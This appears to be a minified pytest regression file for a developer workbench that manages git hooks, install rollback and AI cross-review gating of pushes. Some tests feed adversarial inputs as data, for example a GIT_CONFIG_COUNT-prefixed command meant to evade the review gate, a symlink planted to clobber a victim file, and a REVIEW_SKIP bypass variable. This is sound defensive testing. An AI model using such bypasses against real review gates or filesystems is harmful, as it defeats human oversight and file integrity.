 import wbverify as _wbv35;arch_mod=_load_script('arch_r35',REPO/'bin'/'wb-archive-lab');cr_mod=_load_script('cr_r35',REPO/'bin'/'cross-review');rg_mod=_load_script('rg_r35',REPO/'hooks'/'review-gate.py');real_git=REAL_GIT;h_g=tp/'h-g35';env_g=_ec(h_g);ug=h_g/'user-ghooks';ug.mkdir(parents=True);_stub(ug/'pre-push',"#!/bin/sh\necho 'USER_GLOBAL_PP_REJECT' >&2\nexit 1\n");_stub(ug/'pre-commit',"#!/bin/sh\necho 'USER_GLOBAL_PC_REJECT' >&2\nexit 1\n");_run_ok([real_git,'config','--file',str(h_g/'.gitconfig'),'core.hooksPath',str(ug)],env_g);bare_g=tp/'bg35.git';_init_bare(bare_g,env_g);p_g=h_g/'code/p-glob';p_g.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tp,env_g,'init','-q','-b','main',str(p_g));_setup_repo_cfg(p_g,bare_g,env_g);(p_g/'a.txt').write_text('v1\n');_g(real_git,p_g,env_g,'add','a.txt');_g(real_git,p_g,env_g,'commit','--no-verify','-q','-m','init');_stub(p_g/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');_inst_ok(env_g);assert _run_t([real_git,'-C',str(p_g),'config','--local','--get','core.hooksPath'],env_g).returncode!=0;(p_g/'a.txt').write_text('v2\n');_g(real_git,p_g,env_g,'add','a.txt');r_pc=_run_t([real_git,'-C',str(p_g),'commit','-m','c2'],env_g);assert r_pc.returncode!=0 and 'USER_GLOBAL_PC_REJECT' in r_pc.stderr;_g(real_git,p_g,env_g,'commit','--no-verify','-q','-m','c2');r_pp=_run_t([real_git,'-C',str(p_g),'push','origin','main'],dict(env_g,REVIEW_SKIP='test'));assert r_pp.returncode!=0 and 'USER_GLOBAL_PP_REJECT' in r_pp.stderr;h_tx=tp/'h-tx35';env_tx=dict(_ec(h_tx),WB_INSTALL_TX_ID='tx35');p_tx=h_tx/'code/p-lockrb';p_tx.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tp,env_tx,'init','-q','-b','main',str(p_tx));_stub(p_tx/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');assert _run_t([str(REPO/'install.sh')],env_tx).returncode==0;(p_tx/'.git/config.lock').write_text('locked\n');r_c1=_run_t([str(REPO/'install.sh'),'check'],dict(env_tx,WB_SIMULATE_CHECK_FAIL='1'));assert r_c1.returncode!=0 and(h_tx/'.local/bin/wb-git-pre-push').is_file();assert(h_tx/'.cache/factorio-workbench/install-tx/pending.json').is_file();(p_tx/'.git/config.lock').unlink();r_c2=_run_t([str(REPO/'install.sh'),'check'],env_tx);assert r_c2.returncode!=0 and(not(h_tx/'.local/bin/wb-git-pre-push').exists());assert not(p_tx/'.git/hooks/pre-push').exists()and(not(p_tx/'.git/hooks/.wb-preserved-hookspath.json').exists());assert _run_t([real_git,'-C',str(p_tx),'config','--local','--get','core.hooksPath'],env_tx).returncode!=0;assert not(h_tx/'.cache/factorio-workbench/install-tx/pending.json').exists();vt_e,hb_e,_=cr_mod.evaluate_review_verdict([cr_mod.ReviewerOutcome('codex','codex',None,'ok','Verdict: ISSUES\n### Major\n','',0.1)],2,'gemini',round2_eligible=True);assert vt_e=='issues' and hb_e is True;h_r2=tp/'h-r2e';env_r2=_ec(h_r2);_inst_ok(env_r2);cr_r2=_lbin(h_r2,'cross-review');bare_r2=tp/'br2e.git';_init_bare(bare_r2,env_r2);p_r2=h_r2/'code/p-r2e';p_r2.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tp,env_r2,'init','-q','-b','main',str(p_r2));_setup_repo_cfg(p_r2,bare_r2,env_r2);(p_r2/'x.txt').write_text('1\n');_gac(p_r2,env_r2,'c1','.');_push_seed(p_r2,env_r2,'main');(p_r2/'x.txt').write_text('2\n');_gac(p_r2,env_r2,'c2','.');_stub(h_r2/'.local/bin/codex',"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n- **Major:** fix x.txt:1\\n'\n");assert _rc0([cr_r2,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p_r2),'--diff','origin/main...HEAD','--round','1'],env_r2);notes_r2=tp/'r2e-notes.md';notes_r2.write_text('Resolved Major 1.\n');_stub(h_r2/'.local/bin/codex',"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Major\\n'\n");assert _rc0([cr_r2,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p_r2),'--diff','origin/main...HEAD','--round','2','--notes',str(notes_r2)],env_r2);assert _run_t([real_git,'-C',str(p_r2),'push','origin','main'],env_r2).returncode!=0
 for bad_ok in('Verdict: OK trailing caveat','Verdict: OK\nI found a major issue in install.py that deletes user files.','Verdict: OK\nUnexplained commentary about install.py:42.','Verdict: OK\n### Major\n'):assert not cr_mod._is_consistent_ok(bad_ok);vt_b,hb_b,_=cr_mod.evaluate_review_verdict([cr_mod.ReviewerOutcome('codex','codex',None,'ok',bad_ok,'',0.1)],1,'gemini');assert vt_b=='issues' and hb_b is True
 assert cr_mod._is_consistent_ok('Verdict: OK\n### Blocker\nNone\n### Major\nNone\n');p_inc=tp/'p-inc';_g(real_git,tp,env_g,'init','-q','-b','main',str(p_inc));(p_inc/'.git/broken.cfg').write_text('[bad\n');(p_inc/'.git/config').write_text((p_inc/'.git/config').read_text()+'\n[include]\n\tpath = broken.cfg\n');assert _wbv35.inspect_repo_local_hooks_fast(p_inc)['indeterminate']is True;h_bad=tp/'h-bad35';env_bad=_ec(h_bad);(h_bad/'code/corrupt').mkdir(parents=True);(h_bad/'code/corrupt/.git').write_text('gitdir: /nonexistent/gitdir\n');assert _run_t([str(REPO/'install.sh')],env_bad).returncode!=0;assert not(h_bad/'.gitconfig').exists()or 'hooksPath' not in(h_bad/'.gitconfig').read_text();s35=tp/'s35';s35.mkdir();(s35/'new.txt').write_text('NEW\n');d35=tp/'vault35/Plans/d35';d35.mkdir(parents=True);(d35/'01_first.txt').write_text('FIRST\n');(d35/'02_second.txt').write_text('SECOND\n');orig_ul=os.unlink;ul_calls=[0]
 def _mut_after_first_unlink(p_arg,*a,**kw):
  res=orig_ul(p_arg,*a,**kw)
  if str(p_arg)=='01_first.txt' and ul_calls[0]==0 and('dir_fd' in kw):ul_calls[0]+=1;mfd_u=os.open('02_second.txt',os.O_WRONLY|os.O_TRUNC,dir_fd=kw['dir_fd']);os.write(mfd_u,b'MUTATED_MID_CLEANUP\n');os.close(mfd_u)
  return res
 err_buf=_io.StringIO();old_va,old_h,old_st,old_err=(os.environ.get('VAULT_DIR'),os.environ.get('HOME'),os.environ.get('FACTORIO_WB_STATE'),_sys.stderr);os.environ['VAULT_DIR'],os.environ['HOME'],os.environ['FACTORIO_WB_STATE'],_sys.stderr=(str(tp/'vault35'),str(tp),str(tp/'st35'),err_buf);os.unlink=_mut_after_first_unlink
 try:assert arch_mod.main([str(s35),str(d35),'--overwrite'])==0
 finally:
  os.unlink=orig_ul;_sys.stderr=old_err
  for k_e,v_e in(('VAULT_DIR',old_va),('HOME',old_h),('FACTORIO_WB_STATE',old_st)):
   if v_e is None:os.environ.pop(k_e,None)
   else:os.environ[k_e]=v_e
 w_txt=err_buf.getvalue();assert 'partial' in w_txt.lower()and 'untouched' not in w_txt.lower();assert any((p.read_text()=='MUTATED_MID_CLEANUP\n' for p in list((tp/'st35').rglob('02_second.txt'))+list((tp/'vault35').rglob('02_second.txt'))));h_ch=tp/'h-ch35';env_ch=_ec(h_ch);bare_c=tp/'bc35.git';_init_bare(bare_c,env_ch);p_c=h_ch/'code/p-ch';p_c.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tp,env_ch,'init','-q','-b','main',str(p_c));_setup_repo_cfg(p_c,bare_c,env_ch);(p_c/'scripts').mkdir();_stub(p_c/'scripts/helper.sh','#!/bin/sh\necho HELPER_OK\n');_stub(p_c/'.git/hooks/pre-push','#!/bin/sh\n[ "$(basename "$0")" = "pre-push" ] || exit 11\n"$(dirname "$0")/../../scripts/helper.sh" || exit 12\necho ok > "$(dirname "$0")/ran-sibling.stamp"\nexit 0\n');(p_c/'f.txt').write_text('1\n');_gac(p_c,env_ch,'init','.');_inst_ok(env_ch);assert _rc0([_lbin(h_ch,'wb-git-pre-push'),'install','--repo',str(p_c)],env_ch);assert _run_t([real_git,'-C',str(p_c),'push','origin','main'],dict(env_ch,REVIEW_SKIP='t')).returncode==0;assert(p_c/'.git/hooks/ran-sibling.stamp').is_file();(p_c/'SHA256SUMS').write_text('0'*64+'  f.txt\n');_gac(p_c,env_ch,'add m','SHA256SUMS');m_oid=subprocess.check_output([real_git,'-C',str(p_c),'rev-parse','HEAD:SHA256SUMS'],env=env_ch).decode().strip();assert _wbv35._read_blobs_batched(str(p_c),[m_oid],max_blob_bytes=4)is None;deny_in=rg_mod.handle({'tool':'shell','command':'GIT_CONFIG_COUNT=1 gh pr create --title t'});assert deny_in is not None and 'REVIEW_SKIP' not in deny_in['reason']

def test_r36_reg(tmp_path:Path):
 tp=tmp_path;import sys as _sys,time as _t36
 for sp36 in(str(REPO),str(REPO/'lib')):
  if sp36 not in _sys.path:_sys.path.insert(0,sp36)
 import install as _inst36,wbclean as _wbc36,wbverify as _wbv36;arch_mod=_load_script('arch_r36',REPO/'bin'/'wb-archive-lab');real_git=REAL_GIT;h1=tp/'h1-36';env1=dict(_ec(h1),WB_INSTALL_TX_ID='tx36');p1=h1/'code/p1';p1.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tp,env1,'init','-q','-b','main',str(p1));_stub(p1/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');assert _run_t([str(REPO/'install.sh')],env1).returncode==0;(p1/'.git/config.lock').write_text('lk\n');assert _run_t([str(REPO/'install.sh'),'check'],dict(env1,WB_SIMULATE_CHECK_FAIL='1')).returncode!=0;pend_p=h1/'.cache/factorio-workbench/install-tx/pending.json';pdoc=json.loads(pend_p.read_text());pdoc['ts'] =_t36.time() -301.0;pend_p.write_text(json.dumps(pdoc));_wbc36.clean_dev_caches(home_dir=h1,tmp_dir=tp/'et36',dry_run=False);assert pend_p.is_file();assert _run_t([str(REPO/'install.sh')],env1).returncode!=0 and pend_p.is_file();(p1/'.git/config.lock').unlink();assert _run_t([str(REPO/'install.sh'),'check'],_ec(h1)).returncode!=0;assert not pend_p.exists()and(not(h1/'.local/bin/wb-git-pre-push').exists())and(not(p1/'.git/hooks/pre-push').exists());h2=tp/'h2-36';env2=_ec(h2);p2=h2/'code/p2';p2.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tp,env2,'init','-q','-b','main',str(p2));_stub(p2/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');orig_rec=_wbv36.record_repo_hook_install;old_env2=os.environ.copy()

 def _fail_rec_and_lock(*a, **kw):
  (p2/'.git/config.lock').write_text('lk2\n');raise RuntimeError('simulated registry failure')
 os.environ.update(env2);_wbv36.record_repo_hook_install=_fail_rec_and_lock
 try:assert _inst36.main(['install']) !=0
 finally:_wbv36.record_repo_hook_install=orig_rec;os.environ.clear();os.environ.update(old_env2)
 assert(h2/'.local/bin/wb-git-pre-push').is_file()and(h2/'.cache/factorio-workbench/install-tx/pending.json').is_file();(p2/'.git/config.lock').unlink();assert _run_t([str(REPO/'install.sh'),'check'],env2).returncode!=0;assert not(h2/'.local/bin/wb-git-pre-push').exists()and(not(p2/'.git/hooks/pre-push').exists());assert _run_t([real_git,'-C',str(p2),'config','--local','--get','core.hooksPath'],env2).returncode!=0;p_many=tp/'p-many';_g(real_git,tp,env1,'init','-q','-b','main',str(p_many));many_dir=tp/'many-src';many_dir.mkdir();many_paths= []
 for i in range(2500):mp_i=many_dir/f'm_{i}.txt';mp_i.write_text(f'manifest-{i}\n');many_paths.append(str(mp_i))
 oids_m=subprocess.check_output([real_git,'-C',str(p_many),'hash-object','-w','--stdin-paths'],input=('\n'.join(many_paths) +'\n').encode(),env=env1).decode().splitlines();got_m=_wbv36._read_blobs_batched(str(p_many),oids_m,timeout=10.0);assert got_m is not None and len(got_m) ==2500;s_mnt=tp/'s-mnt36';(s_mnt/'nested').mkdir(parents=True);(s_mnt/'nested/leak.txt').write_text('MOUNTED_SECRET\n');d_mnt=tp/'v36/Plans/out';orig_stx36=arch_mod._linux_statx_mnt_info;old_e36=os.environ.copy();os.environ.update({'VAULT_DIR':str(tp/'v36'),'HOME':str(tp),'FACTORIO_WB_STATE':str(tp/'st36')});arch_mod._linux_statx_mnt_info=lambda dfd,nm='': (200 if nm=='nested' else 100,nm=='nested')
 try:assert arch_mod.main([str(s_mnt),str(d_mnt)]) ==2 and(not d_mnt.exists())
 finally:arch_mod._linux_statx_mnt_info=orig_stx36;os.environ.clear();os.environ.update(old_e36)
 h_lg=tp/'h-lg36';env_lg=_ec(h_lg);_inst_ok(env_lg);bare_lg=tp/'blg.git';_init_bare(bare_lg,env_lg);p_lg=h_lg/'code/p-lg';p_lg.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tp,env_lg,'init','-q','-b','main',str(p_lg));_setup_repo_cfg(p_lg,bare_lg,env_lg)
 for idx_f in range(550):(p_lg/f'pad_{idx_f:04d}.txt').write_text('x\n')
 (p_lg/'scripts').mkdir();_stub(p_lg/'scripts/helper.sh','#!/bin/sh\nexit 0\n');(p_lg/'.git/hooks/state.txt').write_text('v1\n');_stub(p_lg/'.git/hooks/pre-push','#!/bin/sh\n"$(dirname "$0")/../../scripts/helper.sh" || exit 21\nd=$(dirname "$0")\necho v2 > "$d/.st.tmp" && mv "$d/.st.tmp" "$d/state.txt"\nexit 0\n');_gac(p_lg,env_lg,'init550','.');assert _rc0([_lbin(h_lg,'wb-git-pre-push'),'install','--repo',str(p_lg)],env_lg);assert _run_t([real_git,'-C',str(p_lg),'push','origin','main'],dict(env_lg,REVIEW_SKIP='lg')).returncode==0;assert(p_lg/'.git/hooks/state.txt').read_text() =='v2\n';_run_ok([_lbin(h_lg,'wb-memory'),'add','Private Lg Rule','--tags','vulkan,shader','--body','PRIVATE_LG_ONLY_SECRET','--cwd',str(p_lg)],env_lg);hook_mi=str(h_lg/'.local/share/factorio-workbench/hooks/memory-inject.py');r_nocwd=_run_t([hook_mi],dict(env_lg,WB_HOOK_ADAPTER='codex',WB_ALLOW_UNTAGGED_MEMORIES='1'),input=json.dumps({'hook_event_name':'UserPromptSubmit','session_id':'nc1','prompt':'check vulkan shader'}),cwd=str(p_lg));assert 'PRIVATE_LG_ONLY_SECRET' not in r_nocwd.stdout;_g(real_git,p_lg,env_lg,'checkout','-q','-b','side36');(p_lg/'side36.txt').write_text('s\n');_gac(p_lg,env_lg,'side commit','side36.txt');patch36=subprocess.check_output([real_git,'-C',str(p_lg),'format-patch','-1','--stdout','HEAD'],env=env_lg);_g(real_git,p_lg,env_lg,'checkout','-q','main');(p_lg/'main36.txt').write_text('m\n');_gac(p_lg,env_lg,'main commit','main36.txt');_stub(p_lg/'.git/hooks/commit-msg','#!/bin/sh\necho CM_REJECT >&2\nexit 1\n');_stub(p_lg/'.git/hooks/applypatch-msg','#!/bin/sh\ncm="$(git rev-parse --git-path hooks/commit-msg)"\n[ -x "$cm" ] && exec "$cm" "$@"\nexit 0\n');r_mrg=_run_t([real_git,'-C',str(p_lg),'merge','--no-ff','-m','m','side36'],env_lg);assert r_mrg.returncode!=0 and 'CM_REJECT' in r_mrg.stderr;_run_t([real_git,'-C',str(p_lg),'merge','--abort'],env_lg);r_am=subprocess.run([real_git,'-C',str(p_lg),'am'],input=patch36,env=env_lg,capture_output=True,text=False);assert r_am.returncode!=0 and b'CM_REJECT' in r_am.stderr

def test_r37_reg(tmp_path:Path):
 tp=tmp_path;import hashlib as _hl37,sys as _sys,time as _t37
 for _w in(str(REPO),str(REPO/'lib')):
  if _w not in _sys.path:_sys.path.insert(0,_w)
 import install as _inst37,wbmemory as _wbm37,wbverify as _wbv37;_q=_load_script('cr_r37',REPO/'bin'/'cross-review');_f=_load_script('wbmb_r37',REPO/'bin'/'wb-memory');_b=REAL_GIT;h1=tp/'h1-37';_a=_ec(h1);_inst_ok(_a);b1=tp/'b1-37.git';_init_bare(b1,_a);p1=h1/'code/p1';p1.parent.mkdir(parents=True,exist_ok=True);_g(_b,tp,_a,'init','-q','-b','main',str(p1));_setup_repo_cfg(p1,b1,_a);(p1/'a.txt').write_text('1\n');_gac(p1,_a,'init','.');(p1/'.git/hooks/sib_dir').mkdir(parents=True,exist_ok=True);(p1/'.git/hooks/sib_dir/keep.txt').write_text('DO_NOT_DELETE\n');(p1/'.git/hooks/conc.txt').write_text('USER_V1\n');_stub(p1/'.git/hooks/pre-push',f"""#!/bin/sh\n[ "$(basename "$0")" = "pre-push" ] || exit 11\nd=$(dirname "$0")\nrm -f "$d/sib_dir"\necho USER_CONC_EDIT > {str(p1/'.git/hooks/conc.txt')!r}\necho HOOK_STAGED > "$d/.c.tmp"\nexit 1\n""")
 assert _rc0([_lbin(h1,'wb-git-pre-push'),'install','--repo',str(p1),'--preserve-local-hooks'],_a);assert _run_t([_b,'-C',str(p1),'push','origin','main'],dict(_a,REVIEW_SKIP='t')).returncode!=0;assert(p1/'.git/hooks/sib_dir/keep.txt').is_file()and(p1/'.git/hooks/conc.txt').read_text() =='USER_CONC_EDIT\n';h2=tp/'h2-37';_r=dict(_ec(h2),WB_INSTALL_TX_ID='tx37');p2=h2/'code/p2';p2.parent.mkdir(parents=True,exist_ok=True);_g(_b,tp,_r,'init','-q','-b','main',str(p2));_stub(p2/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');assert _run_t([str(REPO/'install.sh')],_r).returncode==0;(p2/'.git/config.lock').write_text('lk\n');assert _run_t([str(REPO/'install.sh'),'check'],dict(_r,WB_SIMULATE_CHECK_FAIL='1')).returncode!=0;_l=h2/'.cache/factorio-workbench/install-tx/pending.json';assert _l.is_file();assert _run_t([str(REPO/'install.sh'),'uninstall'],_ec(h2)).returncode!=0 and _l.is_file()and(h2/'.local/bin/wb-git-pre-push').is_file();(p2/'.git/config.lock').unlink();assert _run_t([str(REPO/'install.sh'),'check'],_ec(h2)).returncode!=0 and(not _l.exists());_m=tp/'h-crash37';_n=_ec(_m);(_m/'.gemini').mkdir(parents=True);(_m/'.gemini/GEMINI.md').write_text('# Pre-crash user notes\n');_s=_run_c(['python3','-c',f"import os,sys;sys.path.insert(0,{str(REPO)!r});import install;(os.environ.update({{'WB_SKIP_VAULT_SEED':'1'}}));install.run_install_with_rollback(install.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False),_before_replace_hook=lambda _d:(os._exit(99) if str(_d).endswith('AGENTS.md') else None))"],_n);assert _s.returncode==99 and(_m/'.cache/factorio-workbench/install-tx/pending.json').is_file();assert _run_t([str(REPO/'install.sh'),'check'],_n).returncode!=0;assert(_m/'.gemini/GEMINI.md').read_text() =='# Pre-crash user notes\n';_h=tp/'shared-ext-hd';_h.mkdir();_stub(_h/'pre-push','#!/bin/sh\nexit 0\n');ps1=tp/'ps1';ps2=tp/'ps2'
 for ps in(ps1,ps2):_g(_b,tp,_a,'init','-q','-b','main',str(ps));_g(_b,ps,_a,'config','--local','core.hooksPath',str(_h));assert _rc0([_lbin(h1,'wb-git-pre-push'),'install','--repo',str(ps)],_a)
 assert _rc0([_lbin(h1,'wb-git-pre-push'),'uninstall','--repo',str(ps1)],_a);assert _wbv37._is_active_managed_pre_push(_h/'pre-push');assert _rc0([_lbin(h1,'wb-git-pre-push'),'uninstall','--repo',str(ps2)],_a);assert not _wbv37._is_our_managed_hook(_h/'pre-push');assert _q._is_substantive_valid_outcome('Verdict: ISSUES\n### Blocker\n')is False;assert _rc0([_lbin(h1,'wb-git-pre-push'),'uninstall','--repo',str(p1)],_a);(p1/'.git/hooks/pre-push').unlink();_push_seed(p1,_a,'main');_c=_lbin(h1,'cross-review');(p1/'a.txt').write_text('2\n');_gac(p1,_a,'c2','a.txt');_stub(h1/'.local/bin/codex',"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Blocker\\n'\n");assert _rc0([_c,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p1),'--diff','origin/main...HEAD','--round','1'],_a);_e=tp/'n37.md';_e.write_text('Fixed.\n');_stub(h1/'.local/bin/codex',"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n- **Minor:** nit at a.txt:1\\n'\n");assert _rc0([_c,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p1),'--diff','origin/main...HEAD','--round','2','--notes',str(_e)],_a);assert _run_t([_b,'-C',str(p1),'push','origin','main'],_a).returncode!=0;_stub(h1/'.local/bin/codex',"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n- **Major:** real at a.txt:1\\n'\n");assert _rc0([_c,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p1),'--diff','origin/main...HEAD','--round','1'],_a);_stub(h1/'.local/bin/codex',"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n- **Minor:** nit at a.txt:1\\n'\n");assert _rc0([_c,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p1),'--diff','origin/main...HEAD','--round','2','--notes',str(_e)],_a);(p1/'a.txt').write_text('3\n');_gac(p1,_a,'c3','a.txt');assert _rc0([_c,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p1),'--diff','origin/main...HEAD','--round','2','--notes',str(_e)],_a);assert _run_t([_b,'-C',str(p1),'push','origin','main'],_a).returncode!=0;_d=tp/'t37';_d.mkdir();l37=_d/'exec-lab';l37.mkdir();_stub(l37/'run.sh','#!/bin/sh\necho ok\n');_t=tp/'v-override37';_j=dict(_a,VAULT_DIR=str(_t),WB_TMP_DIR=str(_d),WB_DEEP_LAB_MIN_BYTES='1');assert _rc0([_lbin(h1,'wb-archive-lab'),str(l37),str(_t/'Plans/2026-12-27-exec-lab')],_j);_k=_t/'Plans/2026-12-27-exec-lab/run.sh';assert os.access(_k,os.X_OK);_x=_run_t([_lbin(h1,'wb-status'),'--deep'],_j);assert 'exec-lab' not in _x.stdout;os.chmod(_k,420);_p=_run_t([_lbin(h1,'wb-status'),'--deep'],_j);assert 'exec-lab' in _p.stdout;_y=_hl37.sha256((p1/'a.txt').read_bytes()).hexdigest();(p1/'dup_glb_manifest.json').write_text('{"assets":[{"path":"missing.bin","sha256":"'+'0'*64+'"}],"assets":[{"path":"a.txt","sha256":"'+_y+'"}]}');_gac(p1,_a,'dup','dup_glb_manifest.json');assert _wbv37.verify_committed_tree_manifests(str(p1),rev='HEAD',verify_hashes=True)['ok']is False;pid_f=tp/'slow-probe.pid';_i=tp/'slow-fac';_stub(_i,f'#!/bin/sh\nsleep 30 &\ncpid=$!\necho "$$ $cpid" > {str(pid_f)!r}\nexit 0\n');_run_t([_lbin(h1,'wb-status')],dict(_a,FACTORIO_BIN=str(_i),WB_STATUS_BUDGET_MS='200'));assert pid_f.is_file()
 for spid in(int(x)for x in pid_f.read_text().split()if x.isdigit()):
  _t37.sleep(0.05);_o=True
  try:
   os.kill(spid,0)
   if ') Z ' in Path(f'/proc/{spid}/stat').read_text():_o=False
  except(ProcessLookupError,FileNotFoundError):_o=False
  assert not _o
 _u=tp/'victim.txt';_u.write_text('SAFE\n');_v=tp/'md37';_v.mkdir(mode=448);(_v/f'.note.md.{os.getpid()}.tmp').symlink_to(_u);_f._atomic_write_md(_v/'note.md','---\nname: n\n---\nhi\n');assert _u.read_text() =='SAFE\n'

def test_r38_reg(tmp_path):
 tp=tmp_path;import hashlib as _hl38,sys as _sys,time as _t38
 for _o in(str(REPO),str(REPO/'lib')):
  if _o not in _sys.path:_sys.path.insert(0,_o)
 import wbconf as _wbc38,wbverify as _wbv38;_a=REAL_GIT;h1=tp/'h1-38';_k=_ec(h1);(h1/'.gemini').mkdir(parents=True);(h1/'.gemini/GEMINI.md').write_text('# Pre-crash GEMINI\n');(h1/'.gitconfig').write_text('[user]\n\tname = U\n\temail = u@e.com\n');_j=h1/'code/p-pres';_j.parent.mkdir(parents=True,exist_ok=True);_g(_a,tp,_k,'init','-q','-b','main',str(_j));_stub(_j/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');_h=f"import os,sys;sys.path.insert(0,{str(REPO)!r});import install,wbverify;orig=wbverify.install_global_git_hooks;wbverify.install_global_git_hooks=lambda *a,**kw:os._exit(98);install.run_install_with_rollback(install.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False))";r_k=_run_c(['python3','-c',_h],_k);assert r_k.returncode==98;assert _run_t([_a,'-C',str(_j),'config','--local','--get','core.hooksPath'],_k).returncode==0;(h1/'.gitconfig').write_text('[user]\n\tname = U\n\temail = u@e.com\n[alias]\n\tst = status\n');(h1/'vault').mkdir(parents=True,exist_ok=True);(h1/'vault/Open Threads.md').write_text('# User created post-crash thread!\n');assert _run_t([str(REPO/'install.sh'),'check'],_k).returncode!=0;assert(h1/'.gemini/GEMINI.md').read_text()=='# Pre-crash GEMINI\n';assert 'st = status' in(h1/'.gitconfig').read_text();assert(h1/'vault/Open Threads.md').read_text()=='# User created post-crash thread!\n';assert _run_t([_a,'-C',str(_j),'config','--local','--get','core.hooksPath'],_k).returncode!=0;assert not(_j/'.git/hooks/pre-push').exists()and(not(h1/'.local/bin/wb-git-pre-push').exists());h2=tp/'h2-38';_b=_ec(h2);_inst_ok(_b);_i=h2/'.cache/factorio-workbench/install-tx';_i.mkdir(parents=True,exist_ok=True);(_i/'pending.json').write_text(json.dumps({'ts':_t38.time(),'home':str(h2.resolve()),'repo_real':str((tp/'other-checkout').resolve()),'tx_id':'foreign-rb','rollback_incomplete':True,'snapshot':{},'post_snapshot':None,'journal':{}}));assert _run_t([str(REPO/'install.sh'),'uninstall'],_b).returncode!=0 and(_i/'pending.json').is_file();(_i/'pending.json').unlink();_p=tp/'bwt38.git';_init_bare(_p,_b);p_m=h2/'code/pm38';p_m.parent.mkdir(parents=True,exist_ok=True);_g(_a,tp,_b,'init','-q','-b','main',str(p_m));_setup_repo_cfg(p_m,_p,_b);(p_m/'a.txt').write_text('1\n');_gac(p_m,_b,'init','.');_push_seed(p_m,_b,'main');_g(_a,p_m,_b,'config','extensions.worktreeConfig','true');wt1=tp/'wt1-38';wt2=tp/'wt2-38';_c=tp/'sh-wt-hd38';_c.mkdir();_stub(_c/'pre-push','#!/bin/sh\nexit 0\n')
 for wti,_r in((wt1,'br1'),(wt2,'br2')):_g(_a,p_m,_b,'worktree','add','-q','-b',_r,str(wti),'main');_g(_a,wti,_b,'config','--worktree','core.hooksPath',str(_c));assert _rc0([_lbin(h2,'wb-git-pre-push'),'install','--repo',str(wti)],_b)
 assert _rc0([_lbin(h2,'wb-git-pre-push'),'uninstall','--repo',str(wt1)],_b);assert _wbv38._is_active_managed_pre_push(_c/'pre-push');assert _rc0([_lbin(h2,'wb-git-pre-push'),'uninstall','--repo',str(wt2)],_b);assert not _wbv38._is_our_managed_hook(_c/'pre-push');_d=_lbin(h2,'cross-review');(p_m/'a.txt').write_text('2\n');_gac(p_m,_b,'c2','a.txt');_stub(h2/'.local/bin/codex',"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n- **Major:** fix a.txt:1\\n'\n");assert _rc0([_d,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p_m),'--diff','origin/main...HEAD','--round','1'],_b);_e=tp/'n38.md';_e.write_text('Fixed.\n');_stub(h2/'.local/bin/codex',"#!/bin/sh\ncat >/dev/null\nsleep 0.2\nprintf 'Verdict: ISSUES\\n- **Minor:** nit\\n'\n");_s=subprocess.Popen([_d,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p_m),'--diff','origin/main...HEAD','--round','2','--notes',str(_e)],env=dict(_b,CLAUDE_SESSION_ID='sa'),stdout=subprocess.PIPE,stderr=subprocess.PIPE);_t=subprocess.Popen([_d,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p_m),'--diff','origin/main...HEAD','--round','2','--notes',str(_e)],env=dict(_b,CLAUDE_SESSION_ID='sb'),stdout=subprocess.PIPE,stderr=subprocess.PIPE);assert _s.wait(timeout=15)==0 and _t.wait(timeout=15)==0;st_cr=h2/'.local/share/factorio-workbench/state/cross-review';_l=sum((1 for nm in('sa.json','sb.json')if json.loads((st_cr/nm).read_text()).get('authorizes_push')is True));assert _l==1;assert _rc0([_a,'-C',str(p_m),'push','origin','main'],_b);(p_m/'run.sh').write_text('#!/bin/sh\necho hi\n');os.chmod(p_m/'run.sh',420);_q=_hl38.sha256((p_m/'run.sh').read_bytes()).hexdigest();(p_m/'ARCHIVE_MANIFEST.json').write_text(json.dumps({'files':['run.sh'],'assets':[{'path':'run.sh','sha256':_q,'bytes':len((p_m/'run.sh').read_bytes()),'executable':True}]}));_gac(p_m,_b,'bad exec mode','run.sh','ARCHIVE_MANIFEST.json');assert _wbv38.verify_committed_tree_manifests(str(p_m),rev='HEAD',verify_hashes=True)['ok']is False;os.chmod(p_m/'run.sh',493);_gac(p_m,_b,'fix exec mode','run.sh');assert _wbv38.verify_committed_tree_manifests(str(p_m),rev='HEAD',verify_hashes=True,check_disk_hashes=True)['ok']is True;os.chmod(p_m/'run.sh',420);assert _wbv38.verify_committed_tree_manifests(str(p_m),rev='HEAD',verify_hashes=True,check_disk_hashes=True)['ok']is False;pid_f38=tp/'orphan38.pids';_m=tp/'slow38';_stub(_m, f'#!/bin/sh\nsleep 30 &\ncpid=$!\necho "$$ $cpid" > {str(pid_f38)!r}\nexit 0\n');_run_t([_lbin(h2,'wb-status')],dict(_b,FACTORIO_BIN=str(_m),WB_STATUS_BUDGET_MS='35'));assert pid_f38.is_file()
